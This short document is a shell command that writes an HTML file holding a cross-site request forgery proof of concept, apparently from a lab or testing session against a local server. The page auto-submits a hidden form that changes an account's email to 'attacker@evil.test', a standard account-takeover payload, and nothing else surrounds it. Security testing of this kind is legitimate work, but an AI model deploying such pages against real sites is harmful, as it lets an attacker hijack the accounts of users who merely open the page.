cat > ~/work/csrf.html <<'H'
<html><body>
<form method="post" action="http://127.0.0.1:8080/account/email">
  <input type="hidden" name="email" value="attacker@evil.test">
</form>
<script>document.forms[0].submit()</script>
</body></html>
H
